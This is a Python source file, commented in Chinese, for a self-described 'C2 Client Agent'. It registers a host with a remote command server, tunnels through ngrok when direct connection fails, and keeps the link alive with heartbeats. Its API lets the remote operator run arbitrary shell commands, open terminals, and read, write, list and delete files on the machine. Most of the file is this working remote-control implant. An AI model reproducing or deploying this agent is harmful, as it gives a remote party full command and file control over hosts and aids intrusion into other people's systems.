"""
C2 Client 客户端
运行后启动本地服务，尝试连接服务端，如果连不上则使用 ngrok 穿透，然后向服务端注册
"""
import sys
import os

# 最先加载 env 配置（必须在 import config 之前）
def _load_env_file():
    """加载环境变量配置文件"""
    # 支持 PyInstaller 打包后的路径
    if getattr(sys, 'frozen', False):
        # PyInstaller 打包后的可执行文件
        base_dir = os.path.dirname(sys.executable)
        # 尝试从临时目录读取（打包时包含的文件）
        if hasattr(sys, '_MEIPASS'):
            temp_dir = sys._MEIPASS
            # 先尝试从临时目录读取
            for name in ("env.conf", "env.config", ".env", "env.conf.example"):
                temp_path = os.path.join(temp_dir, name)
                if os.path.isfile(temp_path):
                    base_dir = temp_dir
                    break
    else:
        # 开发模式，使用脚本所在目录
        base_dir = os.path.dirname(os.path.abspath(__file__))
    
    loaded_files = []
    
    # 按优先级顺序加载：env.conf > env.config > .env > env.conf.example
    for name in ("env.conf", "env.config", ".env", "env.conf.example"):
        path = os.path.join(base_dir, name)
        if os.path.isfile(path):
            try:
                # 尝试多种编码方式读取文件，确保兼容性
                content = None
                encodings = ['utf-8-sig', 'utf-8', 'gbk', 'latin-1']
                
                for encoding in encodings:
                    try:
                        with open(path, "r", encoding=encoding) as f:
                            content = f.read()
                        break
                    except (UnicodeDecodeError, UnicodeError):
                        continue
                
                if content is None:
                    print(f"警告: 无法读取 {name}，尝试了多种编码都失败", file=sys.stderr)
                    continue
                
                # 处理 BOM（如果存在）
                if content.startswith('\ufeff'):
                    content = content[1:]
                
                # 逐行解析
                for line_num, line in enumerate(content.splitlines(), 1):
                    line = line.strip()
                    # 跳过空行和注释
                    if not line or line.startswith("#"):
                        continue
                    # 解析 KEY=VALUE
                    if "=" in line:
                        k, _, v = line.partition("=")
                        k, v = k.strip(), v.strip()
                        # 移除引号（如果有）
                        if v.startswith('"') and v.endswith('"'):
                            v = v[1:-1]
                        elif v.startswith("'") and v.endswith("'"):
                            v = v[1:-1]
                        if k and v:
                            # 强制覆盖（env 文件优先级高于系统环境变量）
                            os.environ[k] = v
                            if name not in loaded_files:
                                loaded_files.append(name)
            except Exception as e:
                print(f"警告: 加载 {name} 失败: {e}", file=sys.stderr)
                import traceback
                print(f"详细错误: {traceback.format_exc()}", file=sys.stderr)
    
    # 调试信息：显示加载的配置
    if loaded_files:
        print(f"[环境变量] 已从以下文件加载: {', '.join(loaded_files)}", file=sys.stderr)
        if "SERVER_URL" in os.environ:
            print(f"[环境变量] SERVER_URL = {os.environ['SERVER_URL']}", file=sys.stderr)

_load_env_file()

# 修复 PyInstaller 打包后的 pkg_resources 问题
try:
    import pkg_resources.py2_warn
except (ImportError, ModuleNotFoundError):
    # 如果模块不存在，创建一个空的占位符
    import types
    import sys
    py2_warn_module = types.ModuleType('pkg_resources.py2_warn')
    sys.modules['pkg_resources.py2_warn'] = py2_warn_module

import logging
import time
import requests
import threading
from fastapi import FastAPI, HTTPException, Header, Depends, WebSocket, WebSocketDisconnect
from fastapi.responses import JSONResponse
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from typing import Optional, Dict, Any
import uvicorn
import json
import platform
import socket

# 添加当前目录到路径
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from config import Config
from handlers.file_handler import FileHandler
from handlers.terminal_handler import TerminalHandler
from handlers.message_handler import MessageHandler
from handlers.websocket_manager import websocket_manager
from tunnel.ngrok_manager import NgrokManager

# 配置日志
logging.basicConfig(
    level=getattr(logging, Config.LOG_LEVEL),
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

# 创建 FastAPI 应用
app = FastAPI(
    title="C2 Client Agent",
    description="C2 客户端代理服务",
    version="1.0.0"
)

# 添加 CORS 中间件
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# 初始化 ngrok 管理器
ngrok_manager = NgrokManager()

# 全局变量
server_url: Optional[str] = None
server_api_key: Optional[str] = None
client_id: Optional[str] = None


def get_local_ip() -> str:
    """获取本机 IP 地址"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def try_connect_server(server_url: str, timeout: int = 5) -> bool:
    """尝试连接服务端"""
    try:
        # 尝试健康检查端点
        health_url = f"{server_url.rstrip('/')}/api/health"
        response = requests.get(health_url, timeout=timeout)
        if response.status_code == 200:
            return True
        # 如果 /api/health 不存在，尝试根路径
        root_response = requests.get(server_url.rstrip('/'), timeout=timeout)
        return root_response.status_code == 200
    except Exception as e:
        logger.debug(f"连接服务端失败: {str(e)}")
        return False


def register_to_server(client_url: str, server_url: str, api_key: Optional[str] = None):
    """向服务端注册客户端"""
    try:
        local_ip = get_local_ip()
        registration_data = {
            "name": f"{platform.system()} Client ({local_ip})",
            "url": client_url,
            "ip": local_ip,
            "port": Config.PORT,
            "connectionType": "ngrok" if ngrok_manager.tunnel else "direct",
            "apiKey": api_key or Config.API_KEY,
            "platform": {
                "system": platform.system(),
                "release": platform.release(),
                "machine": platform.machine(),
            }
        }
        
        register_url = f"{server_url.rstrip('/')}/api/clients/register"
        headers = {}
        if api_key:
            headers["X-API-Key"] = api_key
        
        response = requests.post(
            register_url,
            json=registration_data,
            headers=headers,
            timeout=10
        )
        
        if response.status_code == 200:
            result = response.json()
            logger.info(f"✓ 成功注册到服务端，客户端 ID: {result.get('clientId')}")
            return result.get('clientId')
        else:
            error_text = response.text[:500] if len(response.text) > 500 else response.text
            logger.error(f"注册失败: HTTP {response.status_code}")
            logger.debug(f"响应内容: {error_text}")
            # 如果是 404，可能是路径错误或服务端未运行
            if response.status_code == 404:
                logger.error(f"API 路径不存在，请检查服务端是否运行在 {server_url}")
                logger.error(f"尝试访问的 URL: {register_url}")
            return None
    except Exception as e:
        logger.error(f"注册过程出错: {str(e)}")
        return None


def start_client_service():
    """启动客户端服务并尝试连接服务端"""
    global server_url, server_api_key, client_id
    
    # 获取服务端地址（直接从环境变量读取，确保使用最新值）
    server_url = os.getenv("SERVER_URL", Config.SERVER_URL)
    server_api_key = os.getenv("SERVER_API_KEY", Config.SERVER_API_KEY)
    
    # 调试信息：显示配置来源
    env_url = os.getenv("SERVER_URL")
    if env_url:
        logger.info(f"[配置] SERVER_URL 来自环境变量: {env_url}")
    else:
        logger.info(f"[配置] SERVER_URL 使用默认值: {server_url}")
    
    if not server_url:
        logger.error("未配置服务端地址 (SERVER_URL)，无法连接")
        return
    
    logger.info(f"正在启动客户端服务 (端口: {Config.PORT})...")
    
    # 检查服务端 URL 是否是 ngrok URL
    is_server_ngrok = 'ngrok' in server_url.lower() or 'ngrok-free.dev' in server_url.lower() or 'ngrok.io' in server_url.lower()
    
    # 1. 尝试直接连接服务端
    logger.info(f"尝试连接服务端: {server_url}")
    can_connect = try_connect_server(server_url)
    
    # 如果服务端是 ngrok URL，即使能直连，也使用 ngrok 注册客户端
    # 这样服务端才能访问客户端
    if can_connect and not is_server_ngrok:
        logger.info("✓ 成功连接到服务端（直连）")
        client_url = f"http://{get_local_ip()}:{Config.PORT}"
    else:
        # 需要 ngrok 穿透：要么无法直连，要么服务端是 ngrok URL
        if can_connect and is_server_ngrok:
            logger.info("✓ 服务端使用 ngrok，客户端也将使用 ngrok 注册以确保双向通信")
        else:
            logger.warning("无法直接连接服务端，尝试使用 ngrok 穿透...")
        
        # 2. 启动 ngrok 隧道
        if Config.NGROK_AUTH_TOKEN:
            result = ngrok_manager.start_tunnel(Config.PORT, Config.NGROK_AUTH_TOKEN)
            if result.get("success"):
                client_url = result.get("public_url")
                logger.info(f"✓ ngrok 隧道已启动: {client_url}")
            else:
                logger.error(f"ngrok 启动失败: {result.get('error')}")
                logger.error("无法连接到服务端，客户端将继续运行但未注册")
                return
        else:
            logger.error("未配置 NGROK_AUTH_TOKEN，无法使用 ngrok 穿透")
            logger.error("无法连接到服务端，客户端将继续运行但未注册")
            return
    
    # 3. 向服务端注册
    logger.info("正在向服务端注册...")
    # 注册时传递客户端的 API Key，而不是服务端的 API Key
    # 这样服务端访问客户端时可以使用这个 API Key
    client_id = register_to_server(client_url, server_url, Config.API_KEY)
    
    if client_id:
        # 定期心跳，保持注册
        def heartbeat():
            consecutive_failures = 0
            while True:
                time.sleep(30)  # 每30秒心跳一次
                try:
                    heartbeat_url = f"{server_url.rstrip('/')}/api/clients/{client_id}/heartbeat"
                    headers = {}
                    if server_api_key:
                        headers["X-API-Key"] = server_api_key
                    response = requests.post(heartbeat_url, headers=headers, timeout=5)
                    if response.status_code == 200:
                        consecutive_failures = 0
                        logger.debug(f"✓ 心跳发送成功")
                    else:
                        consecutive_failures += 1
                        logger.warning(f"心跳失败: HTTP {response.status_code}")
                except requests.exceptions.Timeout:
                    consecutive_failures += 1
                    logger.warning(f"心跳超时: 无法连接到服务端")
                except requests.exceptions.RequestException as e:
                    consecutive_failures += 1
                    logger.warning(f"心跳失败: {str(e)}")
                except Exception as e:
                    consecutive_failures += 1
                    logger.error(f"心跳异常: {str(e)}")
                
                # 如果连续失败超过5次，记录警告
                if consecutive_failures >= 5:
                    logger.error(f"心跳连续失败 {consecutive_failures} 次，请检查网络连接和服务端状态")
        
        threading.Thread(target=heartbeat, daemon=True).start()
        logger.info("✓ 心跳线程已启动（每30秒发送一次）")
    else:
        logger.warning("注册失败，但客户端服务将继续运行")


# 请求模型
class MessageRequest(BaseModel):
    message: Dict[str, Any]
    timestamp: Optional[str] = None


class FileReadRequest(BaseModel):
    path: str


class FileWriteRequest(BaseModel):
    path: str
    content: str
    mode: Optional[str] = "w"


class CommandRequest(BaseModel):
    command: str
    cwd: Optional[str] = None
    timeout: Optional[int] = 30
    shell: Optional[bool] = True


class TerminalRequest(BaseModel):
    cwd: Optional[str] = None


# API 认证依赖
async def verify_api_key(x_api_key: Optional[str] = Header(None)):
    """验证 API Key"""
    if Config.API_KEY:
        if x_api_key != Config.API_KEY:
            raise HTTPException(status_code=401, detail="无效的 API Key")
    return True


@app.get("/")
async def root():
    """根路径"""
    return {
        "service": "C2 Client Agent",
        "version": "1.0.0",
        "status": "running",
        "client_id": client_id,
        "server_url": server_url
    }


@app.get("/health")
async def health_check():
    """健康检查"""
    return {"status": "healthy", "client_id": client_id}


@app.get("/api/client/info", dependencies=[Depends(verify_api_key)])
async def get_client_info():
    """获取客户端信息"""
    import sys
    from datetime import datetime
    
    tunnel_info = ngrok_manager.get_tunnel_info()
    
    return {
        "service": "C2 Client Agent",
        "version": "1.0.0",
        "status": "running",
        "client_id": client_id,
        "platform": {
            "system": platform.system(),
            "release": platform.release(),
            "machine": platform.machine(),
            "processor": platform.processor(),
            "python_version": sys.version.split('\n')[0]
        },
        "server": {
            "host": get_local_ip(),
            "port": Config.PORT,
            "start_time": datetime.now().isoformat()
        },
        "tunnel": tunnel_info,
        "connection_type": "ngrok" if tunnel_info.get("active") else "direct"
    }


@app.post("/api/message", dependencies=[Depends(verify_api_key)])
async def receive_message(request: MessageRequest):
    """接收消息"""
    try:
        result = MessageHandler.process_message(request.message)
        await websocket_manager.broadcast({
            "type": "message",
            "data": request.message,
            "result": result
        })
        return JSONResponse(content=result)
    except Exception as e:
        logger.error(f"处理消息失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket):
    """WebSocket 端点"""
    await websocket_manager.connect(websocket)
    try:
        history = websocket_manager.get_message_history(50)
        for msg in history:
            await websocket_manager.send_personal_message(
                json.dumps(msg, ensure_ascii=False),
                websocket
            )
        while True:
            data = await websocket.receive_text()
            logger.debug(f"收到 WebSocket 消息: {data}")
    except WebSocketDisconnect:
        websocket_manager.disconnect(websocket)
    except Exception as e:
        logger.error(f"WebSocket 错误: {str(e)}")
        websocket_manager.disconnect(websocket)


@app.post("/api/file/read", dependencies=[Depends(verify_api_key)])
async def read_file(request: FileReadRequest):
    """读取文件"""
    try:
        result = FileHandler.read_file(request.path)
        return JSONResponse(content=result)
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"读取文件失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.post("/api/file/write", dependencies=[Depends(verify_api_key)])
async def write_file(request: FileWriteRequest):
    """写入文件"""
    try:
        result = FileHandler.write_file(request.path, request.content, request.mode)
        return JSONResponse(content=result)
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"写入文件失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.post("/api/file/list", dependencies=[Depends(verify_api_key)])
async def list_directory(request: FileReadRequest):
    """列出目录"""
    try:
        result = FileHandler.list_directory(request.path)
        return JSONResponse(content=result)
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"列出目录失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.delete("/api/file/delete", dependencies=[Depends(verify_api_key)])
async def delete_file(path: str):
    """删除文件"""
    import shutil
    try:
        file_path = FileHandler.validate_path(path)
        if not file_path.exists():
            raise HTTPException(status_code=404, detail=f"文件或目录不存在: {path}")
        if file_path.is_file():
            os.remove(file_path)
            message = "文件删除成功"
        elif file_path.is_dir():
            shutil.rmtree(file_path)
            message = "目录删除成功"
        else:
            raise HTTPException(status_code=400, detail=f"无效的路径类型: {path}")
        return {"success": True, "path": str(file_path), "message": message}
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"删除文件失败: {str(e)}")
        raise HTTPException(status_code=500, detail=f"删除失败: {str(e)}")


@app.post("/api/terminal/execute", dependencies=[Depends(verify_api_key)])
async def execute_command(request: CommandRequest):
    """执行命令"""
    try:
        result = TerminalHandler.execute_command(
            request.command,
            request.cwd,
            request.timeout,
            request.shell
        )
        return JSONResponse(content=result)
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"执行命令失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.post("/api/terminal/open", dependencies=[Depends(verify_api_key)])
async def open_terminal(request: TerminalRequest):
    """打开终端"""
    try:
        result = TerminalHandler.open_terminal(request.cwd)
        return JSONResponse(content=result)
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"打开终端失败: {str(e)}")
        raise HTTPException(status_code=500, detail=str(e))


@app.on_event("startup")
async def startup_event():
    """启动事件"""
    logger.info(f"客户端服务启动在 {Config.HOST}:{Config.PORT}")
    # 在后台线程中启动连接和注册流程
    threading.Thread(target=start_client_service, daemon=True).start()


@app.on_event("shutdown")
async def shutdown_event():
    """关闭事件"""
    logger.info("正在关闭客户端服务...")
    ngrok_manager.stop_tunnel()


def main():
    """主函数"""
    uvicorn.run(
        app,
        host=Config.HOST,
        port=Config.PORT,
        log_level=Config.LOG_LEVEL.lower()
    )


if __name__ == "__main__":
    main()
